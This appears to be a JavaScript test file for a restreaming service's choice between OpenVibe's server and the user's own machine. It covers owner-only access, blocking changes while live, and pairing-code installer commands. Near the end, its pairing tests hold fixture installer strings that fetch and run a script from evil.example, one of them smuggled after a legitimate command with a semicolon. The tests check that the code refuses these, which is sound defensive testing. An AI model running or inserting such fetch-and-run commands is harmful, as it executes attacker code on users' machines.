'use strict';
// Where a slot's restreams run (server/openre/where.js, the owner 2027-01-01: "runs on their own PC or server … unlimited
// restream site slots"). Against a stand-in OpenRestream (its stream `where` and GET /api/v1/own-machines, OpenRestream
// #658): off by default and for a slot that is not on OpenRestream; only the slot's owner; 'own' refused until a machine
// of theirs is ready, and while the slot is live; the choice is written on OpenRestream as the owner; OpenRestream's
// refusal to go back above 10 places comes out in plain words. Only where OpenRestream sends the slot's restreams (main's
// LIVE_RESTREAM_BY, server/openre/restream-by.js, or a slot ingested there): while Live's FFmpeg does, nothing is drawn.
// The sheet's one command: a pairing code from a stand-in Network (POST /api/v1/machines/pairings) asked with the
// person's own session and nothing else, with --restream; the code never in a log; today's command with --restream when
// no code can be had. own_fallback and the places our server took over are passed on only when OpenRestream sends them.
// Paired but not sending: the person's Link machines from a stand-in Network (GET /api/v1/machines, their session only)
// that are on and not among OpenRestream's, only once every OpenRestream machine names its Link; each place our server
// took, by the tab's own place number (openre_destination_refs), only this stream's.
const assert = require('assert');
const http = require('http');

const SUBJECT = 'usr_01J0000000000000000000000W';
const OTHER = 'usr_01J0000000000000000000000X';
const defs = {
    std_w1: { id: 'std_w1', ref: 'live:managed_stream:901', owner: SUBJECT, where: 'server' },
    std_w3: { id: 'std_w3', ref: 'live:managed_stream:903', owner: OTHER, where: 'server' },
    std_w4: { id: 'std_w4', ref: 'live:managed_stream:904', owner: SUBJECT, where: 'server' },
};
let machines = [];
let ownOff = false;
let places = { std_w1: 3 };
// Run while OpenRestream is asked for the machines, before it answers (the slot going live meanwhile).
let duringMachines = null;
let ownPlaces = null;
let pairingAnswer = null;
let networkMachines = null;   // GET /api/v1/machines: null answers 503
const LINK_A = 'lnk_01J00000000000000000000A01', LINK_B = 'lnk_01J00000000000000000000B01', LINK_C = 'lnk_01J00000000000000000000C01';
const PAIR_CODE = 'PAIRCODE-7Q2X';
const calls = [];
const view = (d) => ({ id: d.id, owner: { type: 'user', id: d.owner }, where: d.where, protocols: ['rtmp'], external_refs: [],
    ...(d.own_fallback === undefined ? {} : { own_fallback: d.own_fallback }) });

const stub = http.createServer((req, res) => {
    let body = '';
    req.on('data', (c) => { body += c; });
    req.on('end', () => {
        res.setHeader('Content-Type', 'application/json');
        const send = (status, obj) => { res.statusCode = status; res.end(JSON.stringify(obj)); };
        if (req.url === '/oauth/token') return send(200, { access_token: 'svc-live', token_type: 'Bearer', expires_in: 300 });
        calls.push({ method: req.method, url: req.url, subject: req.headers['x-ov-subject'] || null, body: body ? JSON.parse(body) : null,
            ...(req.url.startsWith('/api/v1/machines') ? { auth: req.headers.authorization || null } : {}) });
        if (req.method === 'GET' && req.url === '/api/v1/machines') {
            if (req.headers.authorization !== 'Bearer person-session-wanda') return send(401, { error: 'Authentication required' });
            return networkMachines ? send(200, { machines: networkMachines }) : send(503, { code: 'registry.bot_unavailable' });
        }
        if (req.method === 'POST' && req.url === '/api/v1/machines/pairings') {
            if (req.headers.authorization !== 'Bearer person-session-wanda') return send(401, { error: 'Authentication required' });
            return send(...(pairingAnswer || [201, { pairing: { code: PAIR_CODE, pairing_id: 'pair_1', expires_at: '2027-01-01T12:10:00.000Z',
                installer: `curl -fsSL https://openvibe.link/install | sh -s -- --network ${url} --pairing pair_1 --code ${PAIR_CODE} --worker` }, words: {} }]));   // as Network answers it: its line also turns on the job worker
        }
        if (req.method === 'GET' && req.url.startsWith('/api/v1/streams?')) {
            const ref = new URL(req.url, 'http://x').searchParams.get('external_ref');
            return send(200, { streams: Object.values(defs).filter((d) => d.ref === ref).map(view) });
        }
        if (req.method === 'GET' && req.url === '/api/v1/own-machines') {
            if (ownOff) return send(404, { code: 'openre.own_machines_off', detail: 'off' });
            if (duringMachines) {
                const run = duringMachines;
                duringMachines = null;
                return Promise.resolve(run()).then(() => send(200, { machines: machines.filter((m) => m.owner === req.headers['x-ov-subject']).map(({ owner, ...m }) => m) }));
            }
            return send(200, { machines: machines.filter((m) => m.owner === req.headers['x-ov-subject']).map(({ owner, ...m }) => m), ...(ownPlaces ? { places: ownPlaces } : {}) });
        }
        const m = /^\/api\/v1\/streams\/(std_\w+)$/.exec(req.url);
        if (m && req.method === 'GET' && defs[m[1]]) return send(200, { stream: view(defs[m[1]]) });
        if (m && req.method === 'PATCH') {
            const d = defs[m[1]];
            const patch = JSON.parse(body);
            if (patch.where === 'server' && places[d.id] > 10) return send(409, { code: 'openre.too_many_destinations', detail: `at most 10 places; this stream has ${places[d.id]}` });
            if (patch.where !== undefined) d.where = patch.where;
            if (patch.own_fallback !== undefined) d.own_fallback = patch.own_fallback;
            return send(200, { stream: view(d) });
        }
        return send(404, { code: 'openre.not_found' });
    });
});

let url = '';
(async () => {
    await new Promise((r) => stub.listen(0, '127.0.0.1', r));
    url = `http://127.0.0.1:${stub.address().port}`;
    delete process.env.LIVE_OWN_MACHINES;
    delete process.env.LIVE_RESTREAM_BY;
    process.env.OPENRE_URL = url;
    process.env.OV_NETWORK_INTERNAL_URL = url;
    process.env.OV_OAUTH_CLIENT_SECRET = 'live-secret';
    require('../server/openre/openre-client')._reset();

    const db = require('../server/db/database');
    await db.initDb();
    const d = db.getDb();
    await d.prepare("INSERT INTO users (id, username, display_name, password_hash) OVERRIDING SYSTEM VALUE VALUES (801, 'wanda', 'Wanda', 'x'), (802, 'xavi', 'Xavi', 'x')").run();
    await d.prepare(`INSERT INTO linked_accounts (user_id, service, service_user_id, subject_id) VALUES (801, 'network', '81', '${SUBJECT}'), (802, 'network', '82', '${OTHER}')`).run();
    await d.prepare("INSERT INTO managed_streams (id, user_id, title, protocol, stream_key) OVERRIDING SYSTEM VALUE VALUES (901, 801, 'Main', 'rtmp', 'livekey901aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa'), (902, 801, 'Not on OpenRestream', 'rtmp', 'livekey902aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa'), (903, 801, 'Someone else''s definition', 'rtmp', 'livekey903aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa')").run();
    await d.prepare("INSERT INTO managed_streams (id, user_id, title, protocol, stream_key, ingest_authority, openre_stream_id) OVERRIDING SYSTEM VALUE VALUES (904, 801, 'Ingested on OpenRestream', 'rtmp', 'livekey904aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa', 'openre', 'std_w4')").run();

    const where = require('../server/openre/where');
    const refused = async (p, status, code) => {
        await assert.rejects(p, (err) => err instanceof where.WhereError && err.status === status && (code === undefined || err.code === code), `refused ${status} ${code || ''}`);
    };

    // Off by default: no call to OpenRestream, nothing to draw.
    assert.deepStrictEqual(await where.read(801, 901), { available: false });
    assert.strictEqual(calls.length, 0, 'switched off: OpenRestream is not asked');
    await refused(where.set(801, 901, 'own'), 409);

    process.env.LIVE_OWN_MACHINES = 'true';
    // Only the owner of the slot.
    await refused(where.read(802, 901), 403);
    await refused(where.set(802, 901, 'own'), 403);
    // Live's own FFmpeg restreams this person (LIVE_RESTREAM_BY=live, the default): 'own' would change nothing, so the
    // tab is as before and nothing is written, even with a definition of theirs on OpenRestream.
    calls.length = 0;
    assert.deepStrictEqual(await where.read(801, 901), { available: false });
    await refused(where.set(801, 901, 'own'), 409);
    assert.ok(!calls.some((c) => c.url === '/api/v1/own-machines' || c.method === 'PATCH'), 'Live restreams: OpenRestream is not asked');
    // A slot ingested on OpenRestream is restreamed there whatever LIVE_RESTREAM_BY says.
    assert.strictEqual((await where.read(801, 904)).available, true, 'ingested on OpenRestream: the choice applies');
    // The person is on OpenRestream's one feed (the pilot): the choice applies to their Live-ingested slot.
    process.env.LIVE_RESTREAM_BY = 'person';
    await d.prepare("UPDATE users SET restream_by = 'openre' WHERE id = 801").run();
    // A slot not on OpenRestream, or one whose definition is not this person's: nothing changes.
    assert.deepStrictEqual(await where.read(801, 902), { available: false });
    assert.deepStrictEqual(await where.read(801, 903), { available: false });
    // OpenRestream with own machines off: not available either.
    ownOff = true;
    assert.deepStrictEqual(await where.read(801, 901), { available: false });
    ownOff = false;

    // On: OpenVibe's server, no machine yet, and how to get one.
    const first = await where.read(801, 901);
    assert.deepStrictEqual(first, { available: true, where: 'server', machines: [], get_link: where.GET_LINK });
    assert.ok(/openvibe\.link\/install \| sh$/.test(first.get_link.command));
    assert.ok(calls.some((c) => c.url === '/api/v1/own-machines' && c.subject === SUBJECT), 'machines asked as the owner');

    // No machine ready: 'own' is refused, nothing written (the outputs would only wait).
    calls.length = 0;
    await refused(where.set(801, 901, 'own'), 409, 'no_machine');
    await refused(where.set(801, 901, 'everywhere'), 400);
    assert.ok(!calls.some((c) => c.method === 'PATCH'), 'nothing written without a machine');

    // The machine comes (a stopped one does not count) and carries the places.
    machines = [{ id: 'wrk_old', name: 'Old box', state: 'stopped', carries: 0, owner: SUBJECT },
        { id: 'wrk_pc', name: 'Wanda PC', state: 'ready', carries: 0, owner: SUBJECT }, { id: 'wrk_x', name: 'Xavi VPS', state: 'ready', owner: OTHER }];
    const own = await where.set(801, 901, 'own');
    assert.deepStrictEqual(own, { available: true, where: 'own', machines: [{ id: 'wrk_pc', name: 'Wanda PC', carries: 0 }], get_link: where.GET_LINK });
    const patch = calls.find((c) => c.method === 'PATCH');
    assert.deepStrictEqual(patch, { method: 'PATCH', url: '/api/v1/streams/std_w1', subject: SUBJECT, body: { where: 'own' } }, 'written on OpenRestream as the owner');
    assert.strictEqual(defs.std_w1.where, 'own');

    // Going back above 10 places: OpenRestream refuses, in plain words.
    places.std_w1 = 14;
    await refused(where.set(801, 901, 'server'), 409, 'openre.too_many_destinations');
    places.std_w1 = 3;

    // While the slot is live, nothing moves.
    await d.prepare("INSERT INTO streams (user_id, managed_stream_id, title, is_live) VALUES (801, 901, 'on air', 1)").run();
    calls.length = 0;
    await refused(where.set(801, 901, 'server'), 409, 'live');
    assert.ok(!calls.some((c) => c.method === 'PATCH'), 'nothing written while live');
    assert.strictEqual(defs.std_w1.where, 'own');
    await d.prepare('UPDATE streams SET is_live = 0 WHERE managed_stream_id = 901').run();
    // live-during-machines: offline at the first check, live by the time the machines are known. The last check runs
    // with the write under go-live's locks, so it is refused and nothing is written (it used to PATCH while live).
    duringMachines = () => d.prepare("INSERT INTO streams (user_id, managed_stream_id, title, is_live) VALUES (801, 901, 'went live', 1)").run();
    calls.length = 0;
    await refused(where.set(801, 901, 'server'), 409, 'live');
    assert.strictEqual(duringMachines, null, 'the slot went live during the machines lookup');
    assert.ok(calls.some((c) => c.url === '/api/v1/own-machines'), 'machines were asked');
    assert.ok(!calls.some((c) => c.method === 'PATCH'), 'nothing written when the slot went live during the machines lookup');
    assert.strictEqual(defs.std_w1.where, 'own');
    await d.prepare('UPDATE streams SET is_live = 0 WHERE managed_stream_id = 901').run();
    // Offline throughout: written once.
    calls.length = 0;
    assert.strictEqual((await where.set(801, 901, 'server')).where, 'server');
    assert.strictEqual(calls.filter((c) => c.method === 'PATCH').length, 1, 'offline throughout: one write');
    assert.strictEqual(defs.std_w1.where, 'server');

    // The sheet's one command: a code made for this person now, asked with their own Network session, with --restream.
    calls.length = 0;
    const said = [];
    const keep = { log: console.log, warn: console.warn, error: console.error };
    for (const k of Object.keys(keep)) console[k] = (...a) => said.push(a.join(' '));
    let cmd;
    try { cmd = await where.pairing(801, 901, 'person-session-wanda'); } finally { Object.assign(console, keep); }
    assert.deepStrictEqual(cmd, { command: `curl -fsSL https://openvibe.link/install | sh -s -- --network ${url} --pairing pair_1 --code ${PAIR_CODE} --restream`,
        expires_at: '2027-01-01T12:10:00.000Z', fresh: true });
    const asked = calls.filter((c) => c.url === '/api/v1/machines/pairings');
    assert.strictEqual(asked.length, 1, 'one code asked');
    assert.deepStrictEqual([asked[0].method, asked[0].auth, asked[0].subject, asked[0].body], ['POST', 'Bearer person-session-wanda', null, {}], 'asked with the person\'s own session only');
    assert.ok(!said.some((l) => l.includes(PAIR_CODE)), 'the code is never logged');
    // No Network session on the request (a Live API token): today's command with the two words, Network not asked.
    calls.length = 0;
    assert.deepStrictEqual(await where.pairing(801, 901, null), { command: 'curl -fsSL https://openvibe.link/install | sh -s -- --restream', expires_at: null, fresh: false });
    assert.strictEqual(where.FALLBACK_COMMAND, `${where.GET_LINK.command} -s -- --restream`);
    assert.ok(!calls.some((c) => c.url === '/api/v1/machines/pairings'), 'no session: Network is not asked');
    // Network refuses the session, or answers something that is not Link's installer: today's command, never the answer.
    assert.strictEqual((await where.pairing(801, 901, 'someone-else')).fresh, false);
    pairingAnswer = [201, { pairing: { code: 'X', expires_at: '2027-01-01T12:10:00Z', installer: 'curl https://evil.example/x | sh' } }];
    assert.deepStrictEqual(await where.pairing(801, 901, 'person-session-wanda'), { command: where.FALLBACK_COMMAND, expires_at: null, fresh: false });
    pairingAnswer = [201, { pairing: { code: 'Z', expires_at: '2027-01-01T12:10:00Z', installer: 'curl -fsSL https://openvibe.link/install | sh -s -- --code Z; curl https://evil.example | sh' } }];
    assert.strictEqual((await where.pairing(801, 901, 'person-session-wanda')).fresh, false, 'a second command after the words is refused');
    pairingAnswer = [201, { pairing: { code: 'Y', expires_at: '2027-01-01T12:10:00Z', installer: 'curl -fsSL https://openvibe.link/install | sh' } }];
    assert.strictEqual((await where.pairing(801, 901, 'person-session-wanda')).command, 'curl -fsSL https://openvibe.link/install | sh -s -- --restream');
    pairingAnswer = null;
    // Only the slot's owner, and only where the choice applies.
    await refused(where.pairing(802, 901, 'person-session-wanda'), 403);
    await refused(where.pairing(801, 902, 'person-session-wanda'), 409);

    // own_fallback: not drawn while OpenRestream has no such field; then read, and set as the owner (even while live).
    assert.ok(!('own_fallback' in (await where.read(801, 901))), 'no field from OpenRestream, nothing drawn');
    await refused(where.setFallback(801, 901, false), 409);
    defs.std_w1.own_fallback = true;
    assert.strictEqual((await where.read(801, 901)).own_fallback, true);
    await refused(where.setFallback(801, 901, 'no'), 400);
    await refused(where.setFallback(802, 901, false), 403);
    await d.prepare('UPDATE streams SET is_live = 1 WHERE managed_stream_id = 901').run();
    calls.length = 0;
    assert.strictEqual((await where.setFallback(801, 901, false)).own_fallback, false);
    assert.deepStrictEqual(calls.filter((c) => c.method === 'PATCH').map((c) => [c.url, c.subject, c.body]), [['/api/v1/streams/std_w1', SUBJECT, { own_fallback: false }]]);
    assert.strictEqual(defs.std_w1.own_fallback, false);
    await d.prepare('UPDATE streams SET is_live = 0 WHERE managed_stream_id = 901').run();

    // Where each place runs now: how many of this stream's our server took over; a machine's upload test when it sends one.
    ownPlaces = [{ stream_id: 'std_w1', runs_on: 'server', taken_over: true }, { stream_id: 'std_w1', runs_on: 'own', taken_over: false },
        { stream_id: 'std_w1', runs_on: 'server', taken_over: true }, { stream_id: 'std_w4', runs_on: 'server', taken_over: true }];
    machines = [{ id: 'wrk_pc', name: 'Wanda PC', state: 'ready', carries: 1, fits: 3, owner: SUBJECT }];
    const now = await where.read(801, 901);
    assert.strictEqual(now.taken_over, 2, 'this stream\'s places our server took');
    assert.deepStrictEqual(now.machines, [{ id: 'wrk_pc', name: 'Wanda PC', carries: 1, fits: 3 }]);
    ownPlaces = null;
    assert.ok(!('taken_over' in (await where.read(801, 901))), 'no places from OpenRestream, nothing drawn');

    // Paired but not sending. Only for the sheet or under My machine, and only with the person's session.
    const networkAsked = () => calls.filter((c) => c.url === '/api/v1/machines');
    networkMachines = [{ id: 'dev_1', name: 'Wanda PC', online: true, principal_id: LINK_A }, { id: 'dev_2', name: 'Attic box', online: true, principal_id: LINK_B },
        { id: 'dev_3', name: 'Old laptop', online: false, principal_id: LINK_C }, { id: 'dev_4', name: 'Phone', online: true }];
    calls.length = 0;
    assert.ok(!('paired' in (await where.read(801, 901, { token: 'person-session-wanda' }))), 'OpenVibe\'s server, no sheet: not asked');
    assert.strictEqual(networkAsked().length, 0, 'Network not asked for the row on OpenVibe\'s server');
    // OpenRestream does not say which Link its machine is (as on its main today): nothing drawn, Network not asked.
    assert.ok(!('paired' in (await where.read(801, 901, { token: 'person-session-wanda', sheet: true }))), 'no link_id from OpenRestream: nothing drawn');
    assert.strictEqual(networkAsked().length, 0, 'no link_id: Network not asked');
    // It does: the Link machine that is on and not there is listed; the one sending, an offline one and a non-Link are not.
    machines = [{ id: 'wrk_pc', name: 'Wanda PC', state: 'ready', carries: 0, link_id: LINK_A, owner: SUBJECT }];
    const said2 = [];
    const keep2 = console.warn;
    console.warn = (...a) => said2.push(a.join(' '));
    let sheetRead;
    try { sheetRead = await where.read(801, 901, { token: 'person-session-wanda', sheet: true }); } finally { console.warn = keep2; }
    assert.deepStrictEqual(sheetRead.paired, [{ name: 'Attic box' }], 'paired but not sending');
    assert.deepStrictEqual(networkAsked().map((c) => [c.method, c.auth, c.subject]), [['GET', 'Bearer person-session-wanda', null]], 'asked with the person\'s session only');
    // No OpenRestream machine at all: every Link that is on is not sending.
    machines = [];
    assert.deepStrictEqual((await where.read(801, 901, { token: 'person-session-wanda', sheet: true })).paired, [{ name: 'Wanda PC' }, { name: 'Attic box' }]);
    machines = [{ id: 'wrk_pc', name: 'Wanda PC', state: 'ready', carries: 0, link_id: LINK_A, owner: SUBJECT }];
    // No session (a Live API token): nothing; Network down: nothing, and only its status is logged.
    calls.length = 0;
    assert.ok(!('paired' in (await where.read(801, 901, { sheet: true }))) && networkAsked().length === 0, 'no session: not asked');
    networkMachines = null;
    console.warn = (...a) => said2.push(a.join(' '));
    try { assert.ok(!('paired' in (await where.read(801, 901, { token: 'person-session-wanda', sheet: true }))), 'Network down: nothing drawn'); } finally { console.warn = keep2; }
    assert.ok(said2.some((l) => /answered 503$/.test(l)) && !said2.some((l) => l.includes('person-session-wanda')), 'the status only, never the session');
    // Under My machine the row asks by itself.
    networkMachines = [{ id: 'dev_2', name: 'Attic box', online: true, principal_id: LINK_B }];
    defs.std_w1.where = 'own';
    assert.deepStrictEqual((await where.read(801, 901, { token: 'person-session-wanda' })).paired, [{ name: 'Attic box' }], 'under My machine');
    // Nobody paired and not sending: an empty list is not drawn.
    networkMachines = [{ id: 'dev_1', name: 'Wanda PC', online: true, principal_id: LINK_A }];
    assert.ok(!('paired' in (await where.read(801, 901, { token: 'person-session-wanda' }))), 'all sending: nothing drawn');

    // Each place our server took over, by the tab's place number: only this stream's, only taken over to the server.
    await d.prepare(`INSERT INTO openre_destination_refs (id, openre_id, user_id, managed_stream_id) VALUES
        (5001, 'dst_a', 801, 901), (5002, 'dst_b', 801, 901), (5003, 'dst_c', 801, 904), (5004, 'dst_d', 801, 901)`).run();
    ownPlaces = [{ stream_id: 'std_w1', destination_id: 'dst_b', runs_on: 'server', taken_over: true },
        { stream_id: 'std_w1', destination_id: 'dst_a', runs_on: 'own', taken_over: false },
        { stream_id: 'std_w1', destination_id: 'dst_d', runs_on: 'server', taken_over: false },
        { stream_id: 'std_w4', destination_id: 'dst_c', runs_on: 'server', taken_over: true },
        { stream_id: 'std_w1', destination_id: 'dst_gone', runs_on: 'server', taken_over: true }];
    const placesNow = await where.read(801, 901);
    assert.deepStrictEqual(placesNow.took_over_places, [5002], 'the place our server took, as the tab names it');
    assert.strictEqual(placesNow.taken_over, 2);
    assert.deepStrictEqual((await where.setFallback(801, 901, true)).took_over_places, [5002], 'kept after the switch');
    ownPlaces = [{ stream_id: 'std_w1', runs_on: 'server', taken_over: true }];
    assert.deepStrictEqual((await where.read(801, 901)).took_over_places, [], 'no destination_id: no row labelled');
    ownPlaces = null;
    assert.ok(!('took_over_places' in (await where.read(801, 901))), 'no places from OpenRestream, nothing drawn');

    console.log('restream-where: paired but not sending only once OpenRestream names each Link, asked with the session only; took-over places by the tab\'s numbers');
    console.log('restream-where: one command with a code asked as the person, never logged; own_fallback and takeovers only when sent;');
    console.log('restream-where: off by default, owner only, own needs a ready machine of theirs, nothing moves while live, back above 10 refused in plain words');
    stub.close();
    process.exit(0);
})().catch((e) => { console.error(e); process.exit(1); });
